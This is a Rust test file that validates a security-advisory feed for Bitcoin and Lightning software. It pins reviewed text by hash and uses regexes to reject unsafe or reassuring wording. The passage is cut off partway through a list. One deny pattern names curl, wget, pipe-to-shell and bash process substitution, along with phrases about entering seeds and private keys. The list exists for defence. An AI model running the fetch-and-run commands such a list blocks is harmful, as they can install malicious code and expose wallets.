//! Offline validation of the curated starter feed and its inclusion index.
//!
//! The upgrade targets' release values are checked by `gd-advisories`'s
//! `starter_feed_targets` test with its range evaluator; this file checks the
//! documents' shape, coverage, sources, ratings, questions and step safety.
//!
//! Step safety has two lines. The first is `REVIEWED_TEXT`: the sha256 of
//! every operator-facing text, so any change to a word fails until the table
//! is updated in the same commit, where a reviewer sees both. The second is
//! the word lists, the pinned sentences and the clause openers, which catch a
//! step about money, seeds, passphrases or credentials, and any text that
//! claims safety, even when the table was updated without a careful read.
#![cfg(test)]

use std::collections::{BTreeMap, BTreeSet};
use std::fmt;
use std::fs;
use std::path::Path;
use std::sync::LazyLock;

use regex::Regex;
use serde::de::{self, Deserialize, Deserializer, MapAccess, SeqAccess, Visitor};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};

const ALBY_HUB: &str = "x_alby-hub-2026-09-internet-exposed-takeover";
const COLDCARD: &str = "x_coinkite-2026-07-coldcard-weak-seed-entropy";
const BTCPAY_MACAROONS: &str = "CVE-2026-119757";
const CASHU: &str = "PYSEC-2025-89";
const LND_ONION: &str = "CVE-2024-38359";
const RTL: &str = "GHSA-wj92-jhwh-85j5";
const FEDIMINT: &str = "x_fedimint-2026-v0.11.2-security-fixes";
const BRONTIDE: &str = "x_lightning-labs-2026-lnd-brontide-write-allocation-oom";
const DNS: &str = "x_lightning-labs-2026-lnd-dns-bootstrap-type-assertion-panic";
const GOSSIP: &str = "x_lightning-labs-2026-lnd-gossip-validation-barrier-stall";
const TAPD: &str = "x_lightning-labs-2026-lnd-tapd-cancelled-htlc-marked-settled";

// The first line: every operator-facing text, reviewed by hash.

/// The parts of an advisory's operator-facing text that `REVIEWED_TEXT` pins,
/// in its column order (see `text_parts`).
const PARTS: [&str; 6] = [
    "feed playbook",
    "feed questions",
    "feed notes",
    "index entry",
    "corpus playbook",
    "corpus summary and details",
];

/// The sha256 of each advisory's operator-facing text, part by part (see
/// `PARTS`): the feed entry's playbook, its questions, and everything else in
/// it (severity, reasons, notes, targets, references, provenance); the index
/// entry; and the corpus record's own playbook, summary and details. A change
/// to any word fails until this table is updated in the same commit, so every
/// wording change is in front of a reviewer. The failure names the advisory
/// and the part, and gives the new hash to copy in once the new text is read.
const REVIEWED_TEXT: &[(&str, [&str; 6])] = &[
    (
        "CVE-2024-3094",
        [
            "76d01d7a94aba96965f559f542f7b3d733d1c12f4d081026dded5b8d46abb369",
            "fe293d12437256efd16cd03f6c46692ed11c7206cf8c0f4b6a0b59a36d4fcccc",
            "36d894670c8f1dc4c38bbe86fe15630a3d9a2f48475d91489e5675422e7c338d",
            "03eeb55f86eac389b6869ab466d8393d05f1dbf811f6f2a4882eb41d086467f3",
            "1efebf9bad95dd1d225ad13c87f8b544d60fc2d64b3d5762e0113d3b87ba7b35",
            "8e147983c328b52134e916fd3719643c78c58b5ac19e33dc06cf30da65e88363",
        ],
    ),
    (
        "CVE-2024-35202",
        [
            "1b1a9f3af1a693b9cf70950b30e2f6784fe6cd49f54e2810e0613c8020c914ba",
            "b98c5c71ab2766025e0d48ae0ef5331dad3a02cdec254e4710978a7dbb0b9b47",
            "a888f97c5b77b9a1687da8c8d4fd0dd7e847c14b77ab065b5189b99c1013e756",
            "d1c73d4914ed210281e08a4e222d7a0c3decfc823af8dee74d7e9740a738b3a6",
            "df28e1edc551535b7281b8dcb1bb39a42c39417e1b8cd43f29ff8d48b634bbf0",
            "6515c22c1ce08c5d376bd6a4c6beae4e843f69681b1b565f62991d7f7c00a340",
        ],
    ),
    (
        "CVE-2024-38359",
        [
            "0896467a76f8733a803a244bfa0b6fded91c3edfde3654f1d4c91b924b62fc95",
            "29cc38b12ff4445416b1df6ff6fdcf5906adf80f1992b4f2b063e92912079523",
            "c92f832ed617388ca31a578d01245a179c8186a46c386ed9c9804c2bd87c0aec",
            "080c343b10e156a30c21e47ff217a017eedd22dfe3e90a6407d63cd6ea40c270",
            "1cf8060d7ea9fed3aeb90de2a216e6606e2b6db9376d2b03409ee7e1b568eac2",
            "5955e5cfc6424d2bd5388ee587abd85c533ac46070eaa2696c60a6186ffc804c",
        ],
    ),
    (
        "CVE-2024-49379",
        [
            "21423afd03ec048c1bb3c68e525c1ad97c319415b626f106f76bfc0920029463",
            "2e2fc33428e56ec54af5be3de47bd1b98a6c0c7ff67d22bb601aedfba444cba9",
            "ebb76c2eb55a833c6b688dccf2a5b7bbc71284bb36cc76efef6918356c4e5961",
            "326f7ae40948a0a3548b0b8fb793961bd61f60cd3e2f53312f059e33048bb383",
            "1eeca7813c09b7defb2fb5f85e969bf89438a62bd7c3453ee25f74964324cb93",
            "3a68ea4e411cae4f6dd7ae1b07a4c90c7d4f37ea4788565380dd93c626acfdb6",
        ],
    ),
    (
        "CVE-2024-52911",
        [
            "f289d456d4f832c43626dbd7b41c33d8fa06c0c2d2413ad2e02737c555d25719",
            "3b767d5da61bee1970943b6f007ad01eb77088ee043a0095cdf094d97b84b47f",
            "200dd1507eb5ed303b08684e37c5cdb8f6af5c72f247a9f30f2eea4c43657cc1",
            "1afcbd3d38532882b745ade54372f91c345a2a9a220b84aaa6a45e846b156cf0",
            "564e4d5eda5a47769c43ee89d7de7912148a0763909760c57a7d5c67478e002e",
            "c47fc01dd299ba830e2b149e1ce67dbeed16152bc09d311d5d670d9335156f07",
        ],
    ),
    (
        "CVE-2024-52922",
        [
            "7f35ade42f3886a65af65e79259d4a899f1a54e5da01167f6851ad20e4c52531",
            "b98c5c71ab2766025e0d48ae0ef5331dad3a02cdec254e4710978a7dbb0b9b47",
            "43d93018350423e8af9aba77da2c4d9d4a5e28ed7d79ce91afaf19da81a11328",
            "cfe4ff327b75178f8f79e7603e9a1ab562ffa1adf64862cebe63a85fb1237aff",
            "a81cfc041c81c454feb151eff3aa80c38688a9c6a439e430e6fda66e8ec8717c",
            "c0b9f26e452cd6b5c518e3a033890dddfcabe0b790961f27b392c23e050d54ba",
        ],
    ),
    (
        "CVE-2025-46598",
        [
            "b3d4562cef6e8747944776571dd1b619f7631fe4c494a4aa178fd4db9cf2ebaf",
            "b98c5c71ab2766025e0d48ae0ef5331dad3a02cdec254e4710978a7dbb0b9b47",
            "dc141fa3da28418596e907ddeee4441d9ea32939727c45c3620e98dbe7097178",
            "1105a768a6eb258fd5c0e27081079f5af845491cf455c8b55185496cf1aa6beb",
            "a2e3bafcb44858aa7d2ba081d7ba2037259c61a52559df4024ec4b06a79371e2",
            "d1a2351176945290b09481f3c22b4d72489427df46c0297b22d0f047fe8dff30",
        ],
    ),
    (
        "CVE-2025-62859",
        [
            "f7745d621d05c781c770c72b4c31c6421667b117719921de26b1510bbcebd87a",
            "ce13c66c5b40a30eb5d2ec11460236740b6aabad96d555b2d517c1df33064f7d",
            "a69e78dc54ddb6e9758b91cb9d3cb3db2cdea4a5f1a2ceb2467a832d4c60ce7d",
            "e629c05c7a246007124a7d6f908bfcd7bf2ec56e6e01da9401bd7fa66889ae23",
            "7b8203189a1999c534bc0fc66fe012da0c06c9f8f8fe2e1f48e5fe2d4af53f49",
            "b7f4302ab527b32e0708c140d38a4d35e5de18f320e6b1e1b253a6fc1fb9092d",
        ],
    ),
    (
        "CVE-2025-62861",
        [
            "07e06b5a02a0a7654b6f26e8dff36760ab2e938adacf64c46d67235a67eb86d2",
            "2732cccf4e5c55ffd32a890f15011cf944d51d16f7be05dd96d199770a99054a",
            "3fcc7aa1127b59c6e16e7147bfcfad04687e6ba410738a3ff201c876758037b0",
            "2d96515a5451fb7b2496ae10b32d47812b9226648f18643b143dae00d45f0300",
            "8ad15818fd601cc1285ff6d028d210a0fb9730f35c31edd5168f103725f679c0",
            "3bd0d2346f01cc41d9f7ef2c39e447bb8a2aabf6e56d1535ee37ce35f4071a8b",
        ],
    ),
    (
        "CVE-2026-117346",
        [
            "fb88db5622e08d9225f4c75ff2d01937c23f96f1bb09297374370974f58ab48e",
            "4fb53b441d8e4386711dd1cb96bf42b741f5aab90b57c4224b8e6e3f7b295ca5",
            "7fc8dfddb94939a9290e253a031940b4e0672139f9f76f87b966d6c2aef2db10",
            "873adf69bf21f41e152830ee8178900533a180fc044582f637ab61acb1591576",
            "ce0e0fce95b8683ce47d486ec3321c549d5c2449f16b9bba34cf52b51cf9c7c3",
            "6b0a4047299befc9611e17c895b2103f771c02281e6d88d8c56852dbd2ca97d2",
        ],
    ),
    (
        "CVE-2026-117349",
        [
            "73fa591445071df5174cbc1f9e49990365ba7bb9f1d566046c20252b7ab78d62",
            "371da06586bdd62ea108d58d8d1b057da98490308ba64c8bc9d91e30accf2adc",
            "5e8a83ac083948276a53a1a42e0ba11ea1fa9b122aa3aaa31c1b795ea3f6a9e6",
            "b2a6b46b300b279ed540251fa79942f491af118309d1fc3c8f0e93bdb99d07cb",
            "7e20750552375df6b85858f75406b0978f576dcf65d9fbc889dbdebe51c07f6a",
            "3aa6f03678a51ad0b972dc7955cb1759ace1342c6b0aab7709a092e76b6a47b2",
        ],
    ),
    (
        "CVE-2026-119757",
        [
            "f7ab271dd58ba36794d9c0275ded3681fc53cdd0af176cfb57f8f8bfeade8506",
            "cc03a5787bf2bae58168553ee031a56ea7a2f0710966ef397d61bc168eec19b2",
            "4817e32a1d6c3eb97dc7eecc7d2bdb2d7830b54c43c8ea38978d5f5d0ec442a2",
            "d4a1cb9a1dbf149a16e13f7f004b306050111a5aeff0c2857852472b0670e097",
            "19e78db893c7421de13c8253c64179b55d520163b26c447396bf99841b2f56e4",
            "218bef8e6e7c29aa7cba17ed5102706d960244e92425de1e4c159e7634f1eced",
        ],
    ),
    (
        "GHSA-wj92-jhwh-85j5",
        [
            "5cbe650df831423d8d550044c1dd925bf329e0105943800e957d51e447290fdf",
            "d4565a2adfbf02042e3986fd1da6c2cbcd0e09c9a699d451af57f165a545c055",
            "06cf21a3c2303e1633ccfb637103c1905ab415f64ba75beb7473b87b1605a36d",
            "0c096e5efb6384b4a89c7e6bff5aac95576be8cb099dd4e5da9644b2d3a62ddf",
            "666c311333c09f0faffba2da862634e85b39200c669d02ceb13b9f72da74930b",
            "a6ef2cd6420ed13e26206a6f5ffd8960102c29fe520e34cdc81eac27550f3772",
        ],
    ),
    (
        "PYSEC-2025-89",
        [
            "f718ed2f056ea05efc7b7a17d1cc0fb04071f4a1c1b41d91ff0f3027e0619514",
            "dc12451520e92b548241cb09c5b25cfba737764d4a9eacbba66c50a834b91640",
            "77ca1cb2a55360b84f361403b6f8cad7ca075c0b20afc0fb86fb0e493ec5f53e",
            "bcdcbb2073d31cfa4c1df33f95173d6389d0654f5e28bb9ecc098f1fd2098020",
            "6a6b4e2f752cf5679e917ab80b534b4c07c09be55adeb817f85f683affba21c7",
            "a8ccf403400637f2b513398de0dd9293a1832414a89071be201cbc42b263cdc7",
        ],
    ),
    (
        "x_alby-hub-2026-09-internet-exposed-takeover",
        [
            "c3b1e9b8cd0bb4029cd4fa7d8d23fe409b2ea4db2c0a263ca58c84b3b8c79a47",
            "292006af2b2efe57d1e4d4747679da6f462e3f424dc0d364bd493c8149aceab7",
            "16bb05997fd0e66e721d5bc7c56d571e382d18836b3748f83cb19f6739a56ea4",
            "755ac9f0b87fbb4a2a1d2bdae8520f75aefd67ccb37c8a35e5b361767f6f0c0e",
            "d7611da247a23c397f9f64c01581c7eb2fb1f257eff0f8f3047915d3cf9cade0",
            "18b9a996aa7ccb71bc0a1a6696b0af514c407a31a8b6f8ea88a8f6784b8a1ebc",
        ],
    ),
    (
        "x_btcpay-2026-v2.4.7-85-security-findings",
        [
            "f926b7518640e2b7dad8e7e2b8711394bba472c981381a0cdbf3909ba29e24ce",
            "5e2ac30077c1d6c852d56427c16c0626e5805e9a25433dc69f420e10f2709605",
            "f838ab9598e91600cd846e605ff0cd9107a23dfb7ba204bd5b262a116b5af611",
            "7529d3cfc1e6b948a77b8dcfc1d23756fc2881c5c3eeac01b77168b1c489008a",
            "d9e60136d266fc443f41c1ab9bdefbfa5fa4a1890886f80714a1b7a69ca53f59",
            "b99b637b113725f29c9ad79878e0d62a16c9ab85017af4b1c4960923336f28b0",
        ],
    ),
    (
        "x_cln-2026-v26.06.8-unspecified-vulnerabilities",
        [
            "f8f641e85067bdb94aea11c3ff3921ff0ffb71340324838b5553d3a559c5f895",
            "3a7a3fa688ac9bf94825fe76d6cc564d58f18923741a4797cbbd7a72a22a4b12",
            "92e3486819671d442cc14cd6ba900ba21dc5b8198d0fd339b7ef63d684bbbcc4",
            "c80a4c055b182aa45b22fd7d84c69a001175eb0f6f2254cfb4109914e42559c2",
            "d823a4a597861f8508d3abc782cb8a271cd406f2f2261221a584a2790ff9c5da",
            "2207fe1a5010c89bc72ea63160240f3769551bc8d50c39c0f8f0863716bbdd4c",
        ],
    ),
    (
        "x_coinkite-2026-07-coldcard-weak-seed-entropy",
        [
            "58244f2b66a0225ac1e99307f2fe30445ae3fde8364705cd030cd7a17b6bd05b",
            "f2b5450329c3bc82fd74a918154d50146e04894f9793699e29795b332fe45d61",
            "feb0434a26ba42bbe5d66fd4d60186cb59a13616e65cf675bf1d226bd41124b4",
            "1aca0042112ea8da4065e6cd2e543f46bc0dc6967cdd6f310d258438897b831d",
            "046cb150a4c275a15645a97f3e4083bb5efea55a7c1be86b3931170fa315b2ba",
            "f85a279c0079ec0ae68d27917f9852a3e1cefa1632177cd4d17b62cc0c6438db",
        ],
    ),
    (
        "x_fedimint-2026-v0.11.2-security-fixes",
        [
            "9ec690178a9283df565dab1eb42f5351bdd684cca685aab45604680186dd5033",
            "06bb55218774846cfde4cb984d7536f80c48eb15b78d6e935c8590a4338f4b4c",
            "6ccee61d95fe029b599832a829eeddf32ae4338ff88ed909ab0c612c2d5774f0",
            "21cc4d740491d199b9235b7ef37fc5378a527304372fe27a58111a3d7446ff5a",
            "2d3649cb7641b698a13eb084c8fa010b048413cf730aaf9575c72b7fc84e5976",
            "148c4035896ecaa725edc1f1fb6c8c4bd3e6891064062489c9f0c80864cb699a",
        ],
    ),
    (
        "x_lightning-labs-2026-lnd-brontide-write-allocation-oom",
        [
            "744b89ba2c66ff7603352c8858220269cc38e98acbab209ef0f50b8ecda6ebac",
            "29cc38b12ff4445416b1df6ff6fdcf5906adf80f1992b4f2b063e92912079523",
            "d1bdd29364cc3e538450b80f54861043ba344c8952b7dced36db223422c1ea71",
            "daf68535aa0ce503d9a0045bbea0e9310f56f77c708dc52f302c11f50a19941a",
            "b6e76bdcc02d2f72446b8ce559f0e5a1ba704ddf5f613889df0d2efe32503727",
            "d277884f5a6d0929e2bdc19012e1b7b162845792a050df57fb22fde923348980",
        ],
    ),
    (
        "x_lightning-labs-2026-lnd-dns-bootstrap-type-assertion-panic",
        [
            "b648a2f5c4b2fe198167050fae3519f3182c32c23fb25a9734008041439084a5",
            "a18e0fe1d92fadd4dfb592fefe39c4035cf06f36e09aa21acdcf655c7d359658",
            "571854ab3d6df851c91beb510129e619e065581e5540d96bd3f8a04e7bff0723",
            "52e6e48cd3c5f5e683083b55b358db65c08b075e6af662d811f4518feae9d973",
            "dc18c6794a4059ec22fbb41e5d42c39b7f2b37916c98ca41dccf74e83373fef8",
            "045a7ae68aa084fb52cadabdb1715140f0a1a9c60956235de488edbf78860459",
        ],
    ),
    (
        "x_lightning-labs-2026-lnd-gossip-validation-barrier-stall",
        [
            "ae4a6d3f037c8956c0564e329e1bbdccf4dc99be5da177553fe045f0f4ea7a0a",
            "29cc38b12ff4445416b1df6ff6fdcf5906adf80f1992b4f2b063e92912079523",
            "f01bf81dc76557eb91f07f1424d8669ceaf7bb6a1347f6f5fc570ec47c5e9bdd",
            "271a43a4e950f8eea9530e1e1ce2ee7723f006c7d06470f22939a524463a78d8",
            "b1b28696e4e9ca9373b8be3d7b7ab67540843dfbf36701ce34d928ac77252042",
            "1119f3553de4a1b2c30f94ab01b8713c5d2e8e129f5bdf97598f0d75e3eeaf8c",
        ],
    ),
    (
        "x_lightning-labs-2026-lnd-tapd-cancelled-htlc-marked-settled",
        [
            "da5e981eecd3c4217e92b9389043fbaf744275b92839f221bbab40582a001344",
            "4fc41bb31b37ebe54fd639299cc6ca183a52946e98055839730febf5022be6ab",
            "23566e0c08a9a291b28a531a25139e3f803bdd73e1a478c2c410da243fef3856",
            "45e98846fc2a49f5d6a59a2a54de3d6ee2b7bb661dee1d2d9f7717ab218c6778",
            "7f73ce036a48a646aa299581e5bad4ae762d25cda2d47f9c796a5169af1351be",
            "e27ed0fd344102e1aa8f0efdb1e298a196ccc44846ac4c5d949d76761d500c45",
        ],
    ),
];

// Money, seeds, passphrases, invoices and credentials.

/// The one sentence a playbook gives about funds, seeds, passphrases,
/// invoices or credentials, when the vendor published an advisory of its own.
/// Guard Dog gives no steps for them: no stopping point, no timing and no
/// procedure. Each detail of such a step that is wrong or missing loses money,
/// and the vendor's own advisory is the one its makers keep current.
const ADVISORY_FORM: &str = "This advisory involves your {thing}: read {vendor}'s own advisory and follow its instructions; Guard Dog does not give steps for moving funds or handling seeds, passphrases or credentials.";
/// The same sentence when the vendor published no advisory of its own (the
/// record cites a news report, as for Alby Hub): it names the vendor's own
/// instructions, never an advisory the reader cannot find.
const INSTRUCTIONS_FORM: &str = "This advisory involves your {thing}: follow {vendor}'s own instructions; Guard Dog does not give steps for moving funds or handling seeds, passphrases or credentials.";

/// Where a money advisory's vendor sentence sends the reader (see
/// `vendor_form`).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum VendorForm {
    /// To the vendor's own advisory.
    Advisory,
    /// To the vendor's own instructions: it published no advisory.
    Instructions,
}

impl VendorForm {
    fn template(self) -> &'static str {
        match self {
            Self::Advisory => ADVISORY_FORM,
            Self::Instructions => INSTRUCTIONS_FORM,
        }
    }

    fn other(self) -> Self {
        match self {
            Self::Advisory => Self::Instructions,
            Self::Instructions => Self::Advisory,
        }
    }
}

/// What the judge says about a vendor sentence in the wrong form.
const NO_VENDOR_ADVISORY: &str = "names the vendor's own advisory, but the vendor published none; the vendor sentence names the vendor's own instructions";
const VENDOR_ADVISORY_EXISTS: &str = "names the vendor's own instructions, but the vendor published an advisory; the vendor sentence names that advisory";
/// What the judge says about a required fact after the upgrade step.
const FACT_AFTER_UPGRADE: &str =
    "a fact about what upgrading does not fix comes after the upgrade; it must come before it";
/// What a money advisory may say it involves.
const THINGS: &[&str] = &["funds", "seed", "credentials", "funds and credentials"];
/// Every advisory whose remedy involves funds, seeds, passphrases, invoices or
/// credentials, with what it involves and whose advisory or instructions to
/// follow. Each of its playbooks, in the feed and in the corpus, says only what
/// is affected, how to check the version and the upgrade target, plus its
/// vendor sentence once, before the upgrade.
const MONEY_CLASS: &[(&str, &str, &str)] = &[
    (COLDCARD, "seed", "Coinkite"),
    (BTCPAY_MACAROONS, "funds and credentials", "BTCPay Server"),
    (ALBY_HUB, "funds and credentials", "Alby"),
    (RTL, "funds", "Ride The Lightning"),
    (TAPD, "funds", "Lightning Labs"),
];
/// What each playbook of a money advisory states once, in the feed and in the
/// corpus, before the upgrade: what upgrading does not fix, and which seeds
/// count as affected. An upgrade is then never read as the whole remedy.
const REQUIRED_FACTS: &[(&str, &str)] = &[
    (COLDCARD, COLDCARD_UPDATING),
    (COLDCARD, COLDCARD_UNKNOWN),
    (COLDCARD, COLDCARD_DERIVED),
    (BTCPAY_MACAROONS, BTCPAY_STOLEN),
    (ALBY_HUB, ALBY_TAKEN_OVER),
    (TAPD, TAPD_SETTLED),
];
/// The only instructions a money advisory's playbook gives: check, update or
/// upgrade, and treat a seed of unknown origin as affected.
const MONEY_INSTRUCTIONS: &[&str] = &["check", "update", "upgrade", "treat"];
/// Every word a clause of a money advisory's playbook opens with, outside its
/// vendor sentence (see `clause_openers`). None is an instruction beyond
/// `MONEY_INSTRUCTIONS`, and the list must match the playbooks exactly.
const MONEY_OPENERS: &str = "a alby an any at both btcpay check connected does edge firmware forwarded if including is later lightning lnd mk3 mk5 neither newer no not older ride rtl standard such tapd the track treat tunnel unique update updating upgrade upgrading what whether which with";
/// Instruction verbs: `MONEY_OPENERS` holds none beyond `MONEY_INSTRUCTIONS`.
const INSTRUCTION_VERBS: &str = r"(?i)^(take|taking|keep|keeping|close|closing|open|opening|stop|stopping|start|starting|limit|limiting|publish|publishing|connect|reconnect|disconnect|contact|confirm|confirming|review|reviewing|run|running|use|using|set|coordinate|go|look|watch|plan|install|installing|restart|reboot|reindex|turn|share|sharing|give|giving|enable|disable|follow|following|read|ask|call|email|visit|download|log|scan|wait|hold|holding|avoid|isolate|shut|unplug|switch|put|store|record|note|test|try|rebuild|reinstall|rescan|resync|protect|bookmark|make|remove|rely|release|fulfil|fulfill|ship|deliver|refund|return)$";
/// A stopping point or timing. A money advisory's playbook, questions and
/// inclusion reason use none of these outside its vendor sentence.
const STOP_OR_TIMING: &str = r"(?i)\b(do not|don't|never|until|till|once|then|now|immediately|right away|meantime|meanwhile|wait|waiting|first|before you|after you|before upgrading|after upgrading|before updating|after updating)\b";
/// The words a money advisory's owner question may start with: each asks for a
/// fact the matcher needs, never for an action.
const QUESTION_WORDS: &[&str] = &[
    "Is", "Are", "Does", "Do", "Did", "Can", "Could", "Which", "What", "Who", "How", "Was", "Were",
    "Has", "Have",
];

/// Phrases no step or question may contain.
const REFUSED_PHRASES: &str = r"(?i)paste|type your seed|enter your seed|mnemonic into|private key|send (your )?(funds|bitcoin|sats) to|curl |wget |\| *sh\b|bash <\(|password into|macaroon into|rune into";

/// Words and phrases that claim safety, or that nothing is at risk or needs
/// doing. Guard Dog never claims either: no known issues is not the same as
/// secure, and a text that clears funds without knowing what depends on the
/// node (a Lightning node whose only chain monitor it is, say) can be wrong.
/// No operator-facing text uses one, in the feed, the index or the corpus.
/// Risk stated, not cleared, stays ("stay at risk", "does not remove the
/// risk", "a restart does not protect you"), and so do the vendor's own range
/// facts ("earlier releases are not affected").
const ASSURANCE: &str = concat!(
    r"(?i)\b(safe|safely|safer|safest|safety|secure|secured|securely|protected|harmless|immune|invulnerable|riskless|risk-free|risk free|all clear)\b",
    r"|\b(not|never|nothing|no longer) (at|in) (any )?(risk|danger)\b",
    r"|\b(no|without) (real |known |further |other |more )?(risk|danger|threat|harm|action|need|vulnerabilities|vulnerability|issues)\b",
    r"|\bno (funds?|money|coins?|sats?|bitcoins?|balances?|wallets?|keys?|seeds?) (are|is|were|was) (at risk|in danger|involved|affected|exposed)\b",
    r"|\bnothing (else )?(needs|need|is needed|has to|to do|to worry|to fear)\b",
    r"|\bno (funds?|money|coins?|sats?|bitcoins?|balances?) (need|needs|has to|have to)\b",
    r"|\b(do not|don't|does not|doesn't|will not|won't) need to\b",
    r"|\b(funds?|money|coins?|sats?|bitcoins?|balances?|wallets?|keys?|seeds?|nodes?|hubs?|servers?|devices?|channels?|setups?|systems?) (is|are|was|were|stays?|remains?|will be|will stay) (fine|ok|okay|untouched|unaffected|intact|unharmed|not affected)\b",
    r"|\b(do not|don't|need not|needn't) worry\b",
    r"|\bnot (vulnerable|exploitable)\b",
    r"|\b(cannot|can't|will not|won't) (be )?(lose|lost|stolen|steal)\b",
    r"|\b(only|just|merely) (an? )?(slows?|delays?|slowdown|delay|nuisance)\b",
);
/// What the judge says about a text that claims safety or no risk.
const ASSURANCE_LABEL: &str =
    "claims safety, or that nothing is at risk or needs doing; Guard Dog never does";

/// Ways to say no money is or was lost, or that a node comes back on its own.
/// Guard Dog never says either in its own voice: a peer that can kill a node
/// can do it again at every restart and keep it offline past a deadline, and
/// no loss reported so far says nothing about the reader's own funds. A report
/// that opens by naming its source stays (see `ATTRIBUTION`), and so do losses
/// stated ("users lost funds") and a restart the operator makes ("restart LND
/// to clear it").
const LOSS_OR_RECOVERY: &str = concat!(
    // No money lost: "no fund loss", "no loss of funds", "no funds were lost",
    // "no sats lost", "not a single sat was lost", "none of the funds were
    // lost", "funds are not lost", "your funds stay in your wallet", "nothing
    // is lost", "lost no funds", "nobody lost money", "users did not lose
    // funds", "does not lead to fund loss", "without any loss of funds" and
    // "no damage".
    r"(?i)\b(no|zero) (real |known |further |lasting |permanent )?((funds?|money|coins?|sats?|bitcoins?|balances?)[ -]?)?(loss|losses)\b",
    r"|\b(no|zero|not (a single|one|any)|none of( the| your| its)?) (funds?|money|coins?|sats?|satoshis?|bitcoins?|balances?|cents?) ((is|are|was|were|will be|would be|can be|could be|has been|have been|had been|gets?|got) )?(ever )?(lost|stolen|drained)\b",
    r"|\b(funds?|money|coins?|sats?|bitcoins?|balances?) ((is|are|was|were|will be|would be|can be|could be|has been|have been|had been|gets?|got) (not|never)|isn't|aren't|wasn't|weren't) (lost|stolen|drained)\b",
    r"|\b(funds?|money|coins?|sats?|bitcoins?|balances?) (stays?|remains?|will stay|will remain|is still|are still) (in (your|the|its) (wallets?|nodes?|channels?)|where (they are|it is)|there|available|put)\b",
    r"|\bnothing (is |was |gets |got |will be |would be |can be |could be |has been |had been )?(ever )?(lost|stolen|drained)\b",
    r"|\b(lose|loses|lost|losing) no (funds?|money|coins?|sats?|bitcoins?|balances?)\b",
    r"|\b(nobody|no one|no users?|no operators?|no merchants?|no customers?) (has |have |had |will |would |can |could |ever )*(lose|loses|lost|losing)\b",
    r"|\b(does not|doesn't|did not|didn't|do not|don't|will not|won't|would not|wouldn't|could not|couldn't|never) (ever )?(lose|loses|lost|losing)\b",
    r"|(\bnot|n't|\bnever|\bwithout) (cause|causes|caused|causing|lead to|leads to|led to|leading to|result in|results in|resulted in|resulting in|risk|risks|risking|mean|means|meant|involve|involves|involved|involving) (any )?((funds?|money|coins?|sats?|bitcoins?|balances?)[ -]?)?(loss|losses)\b",
    r"|\bwithout (any )?((funds?|money|coins?|sats?|bitcoins?|balances?)[ -]?)?(loss|losses|losing)\b",
    r"|\b(no|without) (lasting |permanent |long-term |long-lasting |real |further |any )?(damage|damages)\b",
    r"|\b(no|without) (lasting|permanent|long-term|long-lasting) (harm|effects?|impact|consequences?)\b",
    // A node that comes back on its own: "restarts cleanly", "recovers on its
    // own", "restarts without a hitch", "comes back once the attacker
    // disconnects" or "after a crash", "a clean restart", "back to normal",
    // "is back online" and "the outage is temporary".
    r"|\b(restarts?|restarted|restarting|reboots?|rebooted|rebooting|recovers?|recovered|recovering|resumes?|resumed|resuming|reconnects?|reconnected|reconnecting|heals?|healed|healing|(comes?|came|coming) back( up| online)?|(starts?|started|runs?|ran|works?|worked) again)( again)? (cleanly|fine|ok|okay|on (its|their) own|by (itself|themselves)|automatically|unharmed|undamaged|normally|without (a |any )?(harm|damage|help|intervention|action|hitch|issues?|problems?|trouble|loss|losing))\b",
    r"|\b(restarts?|restarted|reboots?|rebooted|recovers?|recovered|resumes?|resumed|(comes?|came) back( up| online)?|(starts?|started|runs?|ran|works?|worked) again)( cleanly)? (once|when|after|as soon as) (the |that |an? )?(attackers?|attacks?|peers?|traffic|flood|crash|crashes|outage|panic)\b",
    r"|\b(clean|automatic) (restarts?|recovery|reboots?)\b",
    r"|\bself-(heals?|healing|recovers?|recovering)\b",
    r"|\bback to normal\b",
    r"|\b(is|are|will be) back (up|online)\b",
    r"|\b(is|are|was|were|stays?|remains?) (only |just |merely )?(temporary|transient|short-lived)\b",
);
/// How a report names its source: the sentence opens with one of these, and
/// only its first clause is the source's (up to a comma, semicolon, colon or
/// bracket). Everything else is Guard Dog's own voice, so a source named later
/// ("..., the vendor says"), by name ("Lightning Labs says") or after an
/// opener ("According to the vendor, ...") does not count.
const ATTRIBUTION: &str = r"(?i)^the (project|vendor|maintainers?|release notes|advisory|cited report) (says|said|reports|reported|states|stated|describes|described|writes|wrote|notes|noted|confirms|confirmed) ";
/// What the judge says about a text that says, in Guard Dog's own voice, that
/// no money is lost or that a node comes back on its own.
const LOSS_OR_RECOVERY_LABEL: &str = "says no money is or was lost, or that a node comes back on its own, without naming its source; Guard Dog never says so itself";

/// Words for secrets and credentials. A step or question names one only where
/// `SECRETS_NAMED` allows it for that advisory. Most match as the start of a
/// word, so compounds ("SeedQR", "seedphrase", "passwordless") count too.
const SECRET_TERMS: &[(&str, &str)] = &[
    ("seed", r"(?i)\bseed"),
    ("mnemonic", r"(?i)\bmnemonic"),
    (
        "recovery phrase",
        r"(?i)\brecovery (phrases?|words|terms|kits?|sheets?|cards?)\b",
    ),
    ("passphrase", r"(?i)\bpassphrase"),
    ("password", r"(?i)\bpassword"),
    ("private key", r"(?i)\bprivate keys?\b"),
    ("extended key", r"(?i)\b[xyz](prv|pub)"),
    ("nsec", r"(?i)\bnsec"),
    ("macaroon", r"(?i)\bmacaroon"),
    ("rune", r"(?i)\brunes?\b"),
    ("PIN", r"(?i)\bpins?\b"),
    ("API key", r"(?i)\bapi keys?\b"),
    ("token", r"(?i)\btoken"),
    ("key", r"(?i)\bkeys?\b"),
    ("credential", r"(?i)\bcredential"),
    ("secret", r"(?i)\bsecret"),
    (
        "app connection",
        r"(?i)\bapp connections?\b|\bnwc\b|\bnostr wallet connect\b",
    ),
    (
        "connection string",
        r"(?i)\bconnection (strings?|details|uris?|urls?|codes?|files?)\b|\blndconnect",
    ),
    (
        "access code",
        r"(?i)\b(unlock|login|access|recovery|backup|auth|authentication|verification|pairing|one-time|2fa|totp) codes?\b|\bqr codes?\b",
    ),
    (
        "access file",
        r"(?i)\b(admin|access|auth|login) files?\b|\bprivate (config|configuration|settings)\b",
    ),
];

/// Every reviewed place a step or question names a secret, outside the
/// vendor sentence. The list must match the feed and the corpus exactly, so it
/// can neither grow quietly nor go stale.
const SECRETS_NAMED: &[(&str, &str)] = &[
    // Which seeds are affected, and the passphrase that does not repair one.
    (COLDCARD, "seed"),
    (COLDCARD, "passphrase"),
    // A macaroon already stolen keeps working after the upgrade.
    (BTCPAY_MACAROONS, "macaroon"),
    // A takeover's app connections keep spending without the unlock password.
    (ALBY_HUB, "password"),
    (ALBY_HUB, "app connection"),
